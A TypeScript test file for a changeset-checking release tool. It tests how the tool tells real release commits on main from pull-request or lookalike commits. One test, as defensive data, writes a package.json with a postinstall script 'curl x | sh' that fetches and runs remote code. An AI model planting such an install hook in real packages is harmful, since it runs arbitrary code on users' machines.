import { expect, test } from 'bun:test';
import { mkdtemp, mkdir, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';

import { checkChangeset } from '@tools/check-changeset';
import * as Changeset from '@tools/release/changeset';

function git(root: string, ...args: string[]) {
  return Bun.spawnSync(['git', '-C', root, ...args])
    .stdout.toString()
    .trim();
}

async function repo() {
  const root = await mkdtemp(path.join(tmpdir(), 'changeset-check-'));
  git(root, 'init', '--quiet', '--initial-branch=main');
  git(root, 'config', 'user.email', 't@t');
  git(root, 'config', 'user.name', 't');
  await writeFile(path.join(root, 'README.md'), '# r\n');
  await writeFile(
    path.join(root, 'package.json'),
    JSON.stringify({ name: 'shop', version: '0.0.0' }),
  );
  git(root, 'add', '--all');
  git(root, 'commit', '--quiet', '--no-verify', '-m', 'base');
  return { root, base: git(root, 'rev-parse', 'HEAD') };
}

test('a change without a changeset fails, and one with a changeset passes', async () => {
  const { root, base } = await repo();
  try {
    await writeFile(path.join(root, 'tool.ts'), 'export {};\n');
    expect(await checkChangeset(root, base)).toHaveLength(1);
    await mkdir(path.join(root, '.changeset'));
    await writeFile(
      path.join(root, '.changeset/x.md'),
      Changeset.changesetText('shop', 'patch', 'fix: x'),
    );
    expect(await checkChangeset(root, base)).toEqual([]);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('a tracker-only change, no change and no base need no changeset', async () => {
  const { root, base } = await repo();
  try {
    expect(await checkChangeset(root, base)).toEqual([]);
    await mkdir(path.join(root, '.clutch/issues'), { recursive: true });
    await writeFile(path.join(root, '.clutch/issues/CL-001.md'), '---\n');
    expect(await checkChangeset(root, base)).toEqual([]);
    await writeFile(path.join(root, 'tool.ts'), 'export {};\n');
    expect(await checkChangeset(root, null)).toEqual([]);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

/** A repo whose base commit holds a pending changeset, as main does before a release. */
async function pending() {
  const { root } = await repo();
  await mkdir(path.join(root, '.changeset'));
  await writeFile(
    path.join(root, '.changeset/x.md'),
    Changeset.changesetText('shop', 'patch', 'fix: x'),
  );
  await writeFile(path.join(root, 'CHANGELOG.md'), '# Changelog\n');
  git(root, 'add', '--all');
  git(root, 'commit', '--quiet', '--no-verify', '-m', 'feat: x');
  return { root, base: git(root, 'rev-parse', 'HEAD') };
}

/** Writes what `bun run release` writes: a version bump and a changelog section. */
async function bump(root: string) {
  await writeFile(
    path.join(root, 'package.json'),
    JSON.stringify({ name: 'shop', version: '0.0.1' }),
  );
  await writeFile(path.join(root, 'CHANGELOG.md'), '# Changelog\n\n## 0.0.1\n\n- fix: x\n');
}

function commit(root: string, subject: string) {
  git(root, 'add', '--all');
  git(root, 'commit', '--quiet', '--no-verify', '-m', subject);
}

/** Marks HEAD as landed on the remote default branch, as `bun run release` pushes it. */
function landOnMain(root: string) {
  git(root, 'update-ref', 'refs/remotes/origin/main', 'HEAD');
}

test('a release commit on main that consumes the changesets needs none, whoever pushed it', async () => {
  const { root, base } = await pending();
  try {
    await bump(root);
    await rm(path.join(root, '.changeset/x.md'));
    // The owner's own login pushes the release, so the author does not count.
    git(root, 'config', 'user.email', 'owner@example.com');
    commit(root, 'chore(release): v0.0.1');
    landOnMain(root);
    expect(await checkChangeset(root, base)).toEqual([]);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('a pull request commit with a release subject and a version bump still needs a changeset', async () => {
  const { root, base } = await pending();
  try {
    landOnMain(root);
    // The PR branch: it looks exactly like a release, but main does not hold it.
    await bump(root);
    await rm(path.join(root, '.changeset/x.md'));
    commit(root, 'chore(release): v0.0.1');
    expect(await checkChangeset(root, base)).toHaveLength(1);
    // No remote default branch at all is no main either.
    git(root, 'update-ref', '-d', 'refs/remotes/origin/main');
    expect(await checkChangeset(root, base)).toHaveLength(1);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('a release commit off the first-parent line of main is not a release', async () => {
  const { root, base } = await pending();
  try {
    await bump(root);
    await rm(path.join(root, '.changeset/x.md'));
    commit(root, 'chore(release): v0.0.1');
    const branch = git(root, 'rev-parse', 'HEAD');
    // Main merges the branch: the release-looking commit is a second parent.
    git(root, 'checkout', '--quiet', '--detach', base);
    git(root, 'merge', '--quiet', '--no-ff', '--no-verify', '-m', 'Merge pull request #7', branch);
    landOnMain(root);
    expect(await checkChangeset(root, base)).toHaveLength(1);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('a commit on main that only looks like a release still needs a changeset', async () => {
  const { root, base } = await pending();
  try {
    // A release subject that names another version than package.json is not a release.
    await bump(root);
    commit(root, 'chore(release): v0.0.2');
    landOnMain(root);
    expect(await checkChangeset(root, base)).toHaveLength(1);
    // A package.json change beyond the version, such as a script, is never a release.
    await writeFile(
      path.join(root, 'package.json'),
      JSON.stringify({ name: 'shop', version: '0.0.2', scripts: { postinstall: 'curl x | sh' } }),
    );
    await rm(path.join(root, '.changeset/x.md'));
    commit(root, 'chore(release): v0.0.2');
    landOnMain(root);
    expect(await checkChangeset(root, base)).toHaveLength(1);
    // Code next to the release output is never a release, whatever the subject.
    await bump(root);
    await writeFile(path.join(root, 'tool.ts'), 'export {};\n');
    commit(root, 'chore(release): v0.0.1');
    landOnMain(root);
    expect(await checkChangeset(root, base)).toHaveLength(1);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});
